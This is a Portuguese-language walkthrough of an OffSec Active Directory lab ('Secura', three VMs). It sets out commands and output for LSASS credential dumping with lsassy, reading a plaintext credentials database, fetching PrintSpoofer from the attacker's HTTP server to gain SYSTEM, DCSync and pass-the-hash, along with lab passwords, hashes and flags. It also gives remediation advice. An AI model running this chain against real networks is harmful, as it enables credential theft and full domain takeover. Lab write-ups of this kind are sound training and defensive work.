---
tags: [pentest, ctf, writeup, "OffSec", "active-directory"]
alvo: "192.168.131.95 / 192.168.131.96 / 192.168.131.97"
hostname: "SECURE / ERA / DC01 (secura.yzx)"
plataforma: "OffSec"
servico: "WinRM, MySQL (XAMPP), ManageEngine AppManager, Active Directory"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-09-30"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Secura / Challenge 0 (AD Set — 3 VMs)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `PrintSpoofer64.exe` (upload para o DC01 via HTTP server).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração AD com Credenciais Iniciais](#fase-2--enumeração-ad-com-credenciais-iniciais)
- [Fase 3 — Comprometimento SECURE (.95)](#fase-3--comprometimento-secure-95)
- [Fase 4 — Pivotamento para ERA (.96)](#fase-4--pivotamento-para-era-96)
- [Fase 5 — Comprometimento DC01 (.97)](#fase-5--comprometimento-dc01-97)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Credenciais fornecidas (Eric.Wallows) → WinRM SECURE (.95)
  → Eric.Wallows é admin local → lsassy extrai apache:New2Era4.! em plaintext
    → WinRM ERA (.96) como apache --local-auth
      → MySQL local XAMPP (root sem senha) → database "creds"
        → administrator:Almost4There8.? (admin ERA) → proof.txt ERA
        → charlotte:Game2On4.! → WinRM DC01 (.97)
          → SeImpersonatePrivilege → PrintSpoofer → charlotte vira admin DC
            → DCSync → Administrator hash → Pass-the-Hash → proof.txt DC
```

**Resumo executivo:** O AD Set Secura encadeia três vetores distintos: (1) credencial inicial com admin local via WinRM, (2) lateral movement via lsassy → MySQL local XAMPP com database de credenciais em plaintext, e (3) escalação no DC via SeImpersonatePrivilege com PrintSpoofer sem modo interativo.

---

## Como pensar neste alvo

- **Observação inicial:** Três máquinas Windows. Apenas VM3 (SECURE .95) tem credenciais fornecidas. VM2 (ERA .96) tem MySQL na porta 3306. VM1 (DC01 .97) é o Domain Controller detectado por kerberos/LDAP/DNS.
- **Restrição:** Eric.Wallows não é Domain Admin — os primeiros passos são todos locais ou de enumeração AD básica.
- **Pergunta ofensiva:** "Eric.Wallows tem acesso a outras máquinas além do SECURE? E o que está rodando como serviço no SECURE que pode ter credenciais em memória?"
- **Hipótese:** lsassy vai extrair credenciais de serviços autenticados em memória na SECURE, que poderão ser reutilizadas nas demais VMs como `--local-auth`.
- **Teste → resultado:** lsassy retornou `apache:New2Era4.!` em plaintext. Testado com `--local-auth` na ERA → `(Pwn3d!)` via WinRM. MySQL local revelou banco `creds` com mais credenciais.

---

## Conceitos para iniciante total

### lsassy — Extração de credenciais da memória via WinRM/SMB

- **O que é:** ferramenta que faz dump do processo `lsass.exe` (Local Security Authority Subsystem) remotamente via SMB, extraindo credenciais de usuários autenticados em memória — tanto hashes NTLM quanto senhas em plaintext.
- **Por que o bug existe:** o Windows mantém credenciais em memória para facilitar autenticação transparente (SSO). Qualquer processo com privilégio de admin pode ler essa memória.
- **Efeito prático:** se um serviço (como `apache`) autenticou na máquina recentemente, sua senha aparece em plaintext no lsass.
- **Analogia:** é como encontrar o caderno de senhas que o gerente deixou aberto na mesa — ele anotou tudo para não esquecer.

### MySQL local sem autenticação de rede (XAMPP)

- **O que é:** o XAMPP instala MySQL configurado para ouvir apenas localmente (`127.0.0.1`) e sem senha para o usuário `root` por padrão.
- **Por que o bug existe:** configuração padrão do XAMPP prioriza facilidade de desenvolvimento. Em ambientes de produção/lab que nunca foram endurecidos, essa configuração persiste.
- **Efeito prático:** qualquer usuário com shell na máquina pode executar `mysql -u root` e ler todos os bancos de dados — incluindo um banco chamado `creds` com credenciais de domínio em plaintext.
- **Analogia:** o cofre está trancado com cadeado, mas a chave está pendurada na porta do lado.

### SeImpersonatePrivilege + PrintSpoofer

- **O que é:** `SeImpersonatePrivilege` é um privilégio Windows que permite a um processo "se passar" pelo token de outro processo. PrintSpoofer abusa do serviço Print Spooler (spoolsv.exe) para forçar autenticação de SYSTEM e capturar esse token.
- **Por que o bug existe:** serviços que lidam com autenticação precisam deste privilégio. Contas de serviço e usuários em grupos específicos o recebem, mas o vetor de abuso via named pipes não foi previsto.
- **Efeito prático:** um usuário sem admin pode executar qualquer comando como SYSTEM.
- **Analogia:** você convence o segurança (SYSTEM) a assinar um documento em branco, e depois escreve o que quiser nele.

### Pass-the-Hash (PtH)

- **O que é:** autenticação em protocolos Windows (NTLM) usando o hash da senha em vez da senha em texto claro. O hash é matematicamente equivalente à senha para o protocolo.
- **Por que o bug existe:** o NTLM foi projetado antes de ataques de hash serem considerados. O protocolo aceita o hash diretamente sem verificar se o usuário conhece a senha original.
- **Efeito prático:** com o hash NTLM do Administrator do DC, é possível autenticar em qualquer serviço que aceite NTLM sem saber a senha.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP VM1 (DC01) | `192.168.131.97` |
| IP VM2 (ERA) | `192.168.131.96` |
| IP VM3 (SECURE) | `192.168.131.95` |
| IP do atacante (tun0) | `192.168.45.167` |
| Credenciais fornecidas | `Eric.Wallows / EricLikesRunning800` (VM3 — SECURE) |
| Domínio | `secura.yzx` |
| Ferramentas | nmap, nxc (netexec), impacket-secretsdump, evil-winrm, python3 |
| Binários de ataque | `PrintSpoofer64.exe` |

```bash
echo "192.168.131.97 dc01.secura.yzx dc01 secura.yzx" | sudo tee -a /etc/hosts
echo "192.168.131.96 ms01.secura.yzx era" | sudo tee -a /etc/hosts
echo "192.168.131.95 ms02.secura.yzx secure" | sudo tee -a /etc/hosts
```

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas (3 VMs em paralelo)

**Hipótese/Objetivo:** descobrir quais serviços cada VM expõe e identificar o papel de cada uma no AD Set.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.97
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.96
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.95
```

**Saída obtida — VM1 (.97):**

```
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
```

**Saída obtida — VM2 (.96):**

```
PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3306/tcp  open  mysql
5985/tcp  open  wsman
47001/tcp open  winrm
```

**Saída obtida — VM3 (.95):**

```
PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
8443/tcp  open  https-alt
44444/tcp open  cognex-dataman
```

**O que observar:**
- VM1 (.97): portas 53+88+389+3268 = perfil clássico de **Domain Controller**
- VM2 (.96): porta **3306 MySQL** = banco de dados acessível + WinRM 5985
- VM3 (.95): porta **8443** = aplicação web HTTPS + WinRM 5985 (onde temos credenciais)

### Etapa 2 — Versões e detalhes no DC01

```bash
nmap -p53,88,135,139,389,445,5985,9389 -sC -sV -oN /tmp/nmap_97.txt 192.168.131.97
```

**Saída obtida (relevante):**

```
389/tcp  open  ldap   Microsoft Windows Active Directory LDAP
                      (Domain: secura.yzx, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds  Windows Server 2016 Standard 14393
| smb-os-discovery:
|   Computer name: dc01
|   Domain name: secura.yzx
|   FQDN: dc01.secura.yzx
```

**O que observar:** Domínio `secura.yzx`, hostname `dc01`, Windows Server 2016. Assinar SMB obrigatório no DC (signing:True) — impede SMB relay direto.

**Decisão tomada:** Validar credenciais fornecidas no DC e enumerar usuários do domínio via LDAP.

---

## Fase 2 — Enumeração AD com Credenciais Iniciais

### Validação das credenciais

```bash
nxc smb 192.168.131.97 -u 'Eric.Wallows' -p 'EricLikesRunning800' --continue-on-success
```

**Saída obtida:**

```
SMB  192.168.131.97  445  DC01  [+] secura.yzx\Eric.Wallows:EricLikesRunning800
```

### Enumeração de usuários do domínio via LDAP

```bash
nxc ldap 192.168.131.97 -u 'Eric.Wallows' -p 'EricLikesRunning800' --users
```

**Saída obtida:**

```
LDAP  192.168.131.97  389  DC01  [+] secura.yzx\Eric.Wallows:EricLikesRunning800
LDAP  192.168.131.97  389  DC01  Administrator  2022-08-05 15:04:03
LDAP  192.168.131.97  389  DC01  michael        2022-08-05 15:36:23
LDAP  192.168.131.97  389  DC01  charlotte      2022-08-05 15:37:50
LDAP  192.168.131.97  389  DC01  eric.wallows   2025-01-10 16:26:38
LDAP  192.168.131.97  389  DC01  Admin          <never>
```

### Kerberoasting (sem resultado)

```bash
impacket-GetUserSPNs secura.yzx/Eric.Wallows:EricLikesRunning800 -dc-ip 192.168.131.97
```

**Saída obtida:**

```
No entries found!
```

**Decisão tomada:** Sem SPNs para Kerberoasting. Partir para exploração direta da VM3 (SECURE) onde Eric.Wallows tem credenciais fornecidas.

---

## Fase 3 — Comprometimento SECURE (.95)

### Acesso via WinRM e verificação de privilégios

```bash
nxc winrm 192.168.131.95 -u 'Eric.Wallows' -p 'EricLikesRunning800' -x 'whoami /priv'
```

**Saída obtida (relevante):**

```
WINRM  192.168.131.95  5985  SECURE  [+] secura.yzx\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
...
SeImpersonatePrivilege  Impersonate a client after authentication  Enabled
```

### Confirmar admin local

```bash
nxc winrm 192.168.131.95 -u 'Eric.Wallows' -p 'EricLikesRunning800' -x 'net localgroup administrators'
```

**Saída obtida:**

```
Members:
Admin
Administrator
cloudbase-init
SECURA\Domain Admins
SECURA\eric.wallows        ← eric.wallows é admin local!
```

### Flag SECURE — proof.txt

```bash
nxc winrm 192.168.131.95 -u 'Eric.Wallows' -p 'EricLikesRunning800' \
  -x 'type C:\Users\Administrator\Desktop\proof.txt'
```

```
85599a5ebcd1d73524c656dcd67452a8
```

### lsassy — Extração de credenciais em memória

**O que fazer:** Como Eric.Wallows tem `(Pwn3d!)` (admin local), o lsassy consegue fazer dump do lsass e retornar credenciais em plaintext de contas de serviço autenticadas.

```bash
nxc smb 192.168.131.95 -u 'Eric.Wallows' -p 'EricLikesRunning800' -M lsassy
```

**Saída obtida:**

```
LSASSY  192.168.131.95  445  SECURE  SECURE\Administrator  a51493b0b06e5e35f855245e71af1d14
LSASSY  192.168.131.95  445  SECURE  era.secura.local\apache  New2Era4.!
LSASSY  192.168.131.95  445  SECURE  SECURE\cloudbase-init  e987d382c1bd22895dc6406cabfb59ab
```

**O que observar:** `apache:New2Era4.!` é uma credencial de **outro host** (era.secura.local). Testar imediatamente como `--local-auth` na ERA.

---

## Fase 4 — Pivotamento para ERA (.96)

### Acesso via WinRM com apache (--local-auth)

**Por que --local-auth:** a conta `apache` existe localmente na ERA, não no domínio.

```bash
nxc winrm 192.168.131.96 -u 'apache' -p 'New2Era4.!' --local-auth
```

**Saída obtida:**

```
WINRM  192.168.131.96  5985  ERA  [+] ERA\apache:New2Era4.! (Pwn3d!)
```

### Reconhecimento na ERA

```bash
nxc winrm 192.168.131.96 -u 'apache' -p 'New2Era4.!' --local-auth -x 'Get-ChildItem C:\'
```

**Saída obtida:**

```
d-----  Program Files
d-----  Program Files (x86)
d-----  Users
d-----  Windows
d-----  xampp          ← XAMPP instalado!
-a----  output.txt
```

### MySQL local — Database de credenciais

**Por que funciona:** XAMPP instala MySQL com usuário `root` sem senha, ouvindo apenas localmente. Apache (user WinRM) pode executar o binário mysql.exe.

```bash
nxc winrm 192.168.131.96 -u 'apache' -p 'New2Era4.!' --local-auth \
  -x 'C:\xampp\mysql\bin\mysql.exe -u root -e "show databases;"'
```

**Saída obtida:**

```
Database
creds         ← banco de credenciais!
information_schema
mysql
performance_schema
phpmyadmin
test
```

```bash
nxc winrm 192.168.131.96 -u 'apache' -p 'New2Era4.!' --local-auth \
  -x 'C:\xampp\mysql\bin\mysql.exe -u root -e "use creds; show tables; select * from creds;"'
```

**Saída obtida:**

```
Tables_in_creds
creds

name           pass
administrator  Almost4There8.?
charlotte      Game2On4.!
```

**Decisão tomada:** Testar `administrator:Almost4There8.?` como admin local na ERA e `charlotte:Game2On4.!` no DC.

### Validação e flags da ERA

```bash
nxc winrm 192.168.131.96 -u 'administrator' -p 'Almost4There8.?' --local-auth
# ERA\administrator:Almost4There8.? (Pwn3d!)

nxc smb 192.168.131.97 -u 'charlotte' -p 'Game2On4.!'
# secura.yzx\charlotte:Game2On4.! [+]
```

```bash
nxc winrm 192.168.131.96 -u 'administrator' -p 'Almost4There8.?' --local-auth \
  -x 'type C:\Users\Administrator\Desktop\proof.txt'
```

**Flag ERA — proof.txt:**

```
a9dd60d2573659532e0eba7f97532ad1
```

---

## Fase 5 — Comprometimento DC01 (.97)

### Acesso via WinRM com charlotte

```bash
nxc winrm 192.168.131.97 -u 'charlotte' -p 'Game2On4.!'
# secura.yzx\charlotte:Game2On4.! (Pwn3d!)
```

### Flag local.txt de charlotte no DC

```bash
nxc winrm 192.168.131.97 -u 'charlotte' -p 'Game2On4.!' \
  -x 'type C:\Users\charlotte\Desktop\local.txt'
```

**Flag DC01 — local.txt:**

```
d87ae768dd1b5b583ec30cd71b549be6
```

### Verificar SeImpersonatePrivilege

```bash
nxc winrm 192.168.131.97 -u 'charlotte' -p 'Game2On4.!' -x 'whoami /priv'
```

**Saída obtida:**

```
SeImpersonatePrivilege  Impersonate a client after authentication  Enabled
```

### PrintSpoofer — Escalação para SYSTEM no DC

**Por que sem `-i`:** Via WinRM/PowerShell remoto não há TTY interativo. A flag `-i` (modo interativo) falha. Usar `-c "comando"` executa o comando como SYSTEM usando `CreateProcessWithTokenW()`.

```bash
# 1. Servir PrintSpoofer do Kali
python3 -m http.server 8000 -d /root/Documentos/PENTEST_TOOLS/PRIVESC_WINDOWS/

# 2. Upload para o DC
nxc winrm 192.168.131.97 -u 'charlotte' -p 'Game2On4.!' \
  -x "Invoke-WebRequest -Uri 'http://192.168.45.167:8000/PrintSpoofer64.exe' -OutFile 'C:\Windows\Temp\ps64.exe'"

# 3. Verificar upload
nxc winrm 192.168.131.97 -u 'charlotte' -p 'Game2On4.!' \
  -x 'Test-Path C:\Windows\Temp\ps64.exe'
# True

# 4. Adicionar charlotte ao grupo Administrators como SYSTEM
nxc winrm 192.168.131.97 -u 'charlotte' -p 'Game2On4.!' \
  -x 'C:\Windows\Temp\ps64.exe -c "net localgroup administrators charlotte /add"'
```

**Saída obtida:**

```
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[!] CreateProcessAsUser() failed because of a missing privilege, retrying with CreateProcessWithTokenW().
[+] CreateProcessWithTokenW() OK
```

### Confirmação — charlotte é agora Domain Admin (admin local do DC)

```bash
nxc winrm 192.168.131.97 -u 'charlotte' -p 'Game2On4.!' -x 'net localgroup administrators'
```

**Saída obtida:**

```
Admin
Administrator
charlotte          ← adicionada com sucesso!
```

### DCSync — Dump de todos os hashes do domínio

```bash
impacket-secretsdump secura.yzx/charlotte:'Game2On4.!'@192.168.131.97 -just-dc
```

**Saída obtida:**

```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:d38e7c66048f80fd9566ab85afca76b1:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:431f60ffa71152f8445bea272663d7c3:::
secura.yzx\michael:1103:::86593b65670ad9905e397ed56e6a86f3:::
secura.yzx\charlotte:1104:::dd76c2d1f3dd82f52fd7a233b37ce1c5:::
secura.yzx\eric.wallows:4101:::a1f18f9362b5485cca07aedda6792454:::
```

### Pass-the-Hash — Acesso como Administrator do domínio

```bash
nxc winrm 192.168.131.97 -u 'Administrator' -H 'd38e7c66048f80fd9566ab85afca76b1' \
  -x 'type C:\Users\Administrator.DC01\Desktop\proof.txt'
```

**Flag DC01 — proof.txt:**

```
000029eda5e593b7ab5bcaa44b795212
```

---

## Resumo de Flags

| Máquina | IP | Arquivo | Flag |
|---|---|---|---|
| SECURE | 192.168.131.95 | proof.txt (Administrator Desktop) | `85599a5ebcd1d73524c656dcd67452a8` |
| ERA | 192.168.131.96 | proof.txt (Administrator Desktop) | `a9dd60d2573659532e0eba7f97532ad1` |
| DC01 | 192.168.131.97 | local.txt (charlotte Desktop) | `d87ae768dd1b5b583ec30cd71b549be6` |
| DC01 | 192.168.131.97 | proof.txt (Administrator.DC01 Desktop) | `000029eda5e593b7ab5bcaa44b795212` |

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `impacket-secretsdump` falhou com DRSUAPI error | charlotte ainda não era admin do DC | PrintSpoofer adicionou charlotte ao grupo Administrators primeiro |
| PrintSpoofer com `-i` retornou `CreateProcessAsUser() failed` | WinRM não tem TTY interativo | Usar `-c "comando"` sem `-i` — usa `CreateProcessWithTokenW()` que funciona sem TTY |
| MySQL na ERA não aceitava conexão remota | `bind-address = 127.0.0.1` na config do XAMPP | Executar `mysql.exe` localmente via WinRM em vez de conectar remotamente |
| `nxc smb --lsa` na ERA retornou só o machine account | apache não tem admin local via SMB | Usar `administrator:Almost4There8.?` com `--local-auth` para dump |
| ManageEngine AppManager exploit (CVE-2020-14008) não retornou shell | JAR compilado com `--release 7` (não suportado no JDK 25); e depois shell não conectou | Caminho descartado — acesso já era possível via outros vetores mais diretos |
| proof.txt não encontrado em `C:\Users\Administrator\Desktop\` no DC | Perfil do Administrator tem nome `Administrator.DC01` (domínio diferente do local) | Usar `C:\Users\Administrator.DC01\Desktop\proof.txt` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| lsassy extraiu apache:New2Era4.! em plaintext | Credencial de serviço armazenada em memória LSASS sem proteção (LSA Protection desabilitado) | Habilitar LSA Protection: `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\RunAsPPL = 1` |
| MySQL root sem senha em XAMPP | Configuração padrão do XAMPP nunca endurecida para ambiente de produção/lab | Definir senha forte para root; restringir acesso ao socket Unix apenas; remover banco `test` e `creds` |
| Database `creds` com senhas em plaintext | Credenciais de domínio armazenadas sem hashing em banco MySQL local | Nunca armazenar credenciais em plaintext; usar gerenciador de senhas; rotacionar credenciais |
| charlotte com SeImpersonatePrivilege no DC | Conta de usuário comum com privilégio de impersonação — inadequado para conta não-serviço | Remover SeImpersonatePrivilege de contas não-serviço; limitar ao grupo `IIS_IUSRS` e contas de serviço |
| PrintSpoofer funcional via WinRM | Print Spooler rodando no DC01 (desnecessário em DCs modernos) | Desabilitar Print Spooler em Domain Controllers: `Stop-Service Spooler; Set-Service Spooler -StartupType Disabled` |
| DCSync possível com admin local no DC | Adicionar usuário ao grupo local Administrators via SYSTEM já concede direitos de replicação | Princípio do menor privilégio; monitorar adições ao grupo Administrators do DC; alertas de DCSync via Defender/SIEM |

---

## Glossário

- **lsassy** — ferramenta que extrai credenciais do processo lsass.exe remotamente via SMB, retornando hashes NTLM e senhas em plaintext de contas autenticadas.
- **LSASS** — Local Security Authority Subsystem Service; processo Windows responsável por autenticação e armazenamento de credenciais em memória.
- **XAMPP** — pacote open-source que instala Apache, MySQL, PHP no Windows; configuração padrão insegura (MySQL root sem senha).
- **SeImpersonatePrivilege** — privilégio Windows que permite impersonar o token de segurança de outro processo; abusado por ferramentas como PrintSpoofer.
- **PrintSpoofer** — exploits do serviço Print Spooler para capturar token SYSTEM via named pipe, convertendo SeImpersonatePrivilege em execução como SYSTEM.
- **Named pipe** — mecanismo de comunicação inter-processo no Windows; PrintSpoofer cria um pipe que faz SYSTEM se autenticar nele.
- **DCSync** — técnica que abusa de privilégios de replicação do AD para extrair todos os hashes do domínio sem acesso físico ao NTDS.dit.
- **Pass-the-Hash (PtH)** — autenticação em NTLM usando o hash da senha diretamente, sem precisar da senha em texto claro.
- **NTLM hash** — forma de armazenamento de senha Windows (MD4 do password Unicode); equivalente funcional à senha para autenticação NTLM.
- **WinRM** — Windows Remote Management; protocolo de gerenciamento remoto (porta 5985 HTTP, 5986 HTTPS); equivalente ao SSH do Windows.
- **nxc / netexec** — fork do crackmapexec; ferramenta de enumeração e exploração para protocolos Windows (SMB, WinRM, LDAP, MySQL).
- **`(Pwn3d!)`** — indicador do nxc/nxc que confirma admin local no alvo via SMB ou WinRM.
- **`--local-auth`** — flag do nxc que autentica contra o banco SAM local da máquina em vez do domínio.
- **LSA Protection** — proteção do processo LSASS contra acesso de memória não autorizado; quando habilitada, impede lsassy e mimikatz.
- **Domain Admin** — grupo do AD com controle total sobre todo o domínio, incluindo replicação (DCSync).
- **`CreateProcessWithTokenW()`** — função Windows usada pelo PrintSpoofer como fallback quando `CreateProcessAsUser()` falha por falta de privilégio; funciona sem TTY interativo.

---

## Checklist final

- [x] Portas: `nmap -p-` completo nas 3 VMs antes do scan detalhado
- [x] Credenciais fornecidas validadas no DC via `nxc smb`
- [x] Kerberoasting tentado (sem SPNs)
- [x] lsassy executado imediatamente após `(Pwn3d!)` — antes de LSA dump
- [x] Credencial de serviço testada com `--local-auth` em todos os outros hosts
- [x] MySQL local executado via WinRM (não diretamente pela rede)
- [x] Database `creds` totalmente dumpada
- [x] PrintSpoofer testado sem `-i` via WinRM (evita falha de TTY)
- [x] Grupo Administrators verificado após PrintSpoofer
- [x] DCSync executado com `impacket-secretsdump -just-dc`
- [x] proof.txt do DC localizado em `Administrator.DC01` (não `Administrator`)
- [x] Flags verificadas por conteúdo, não só por existência

---

## Cadeia de exploração resumida

```
nmap 3 VMs → DC01 (.97) + ERA (.96 MySQL) + SECURE (.95 WinRM)
  → nxc smb DC01 → Eric.Wallows válido no domínio
  → nxc winrm SECURE → (Pwn3d!) — eric.wallows é admin local
    → lsassy → apache:New2Era4.! (plaintext de conta de serviço)
      → nxc winrm ERA --local-auth → (Pwn3d!)
        → mysql.exe local → database creds
          → administrator:Almost4There8.? → admin ERA → proof.txt ERA
          → charlotte:Game2On4.! → WinRM DC01 (Pwn3d!)
            → SeImpersonatePrivilege → PrintSpoofer -c → charlotte = Administrators DC
              → DCSync → Administrator:d38e7c66... (hash NTLM)
                → Pass-the-Hash → proof.txt DC01
```
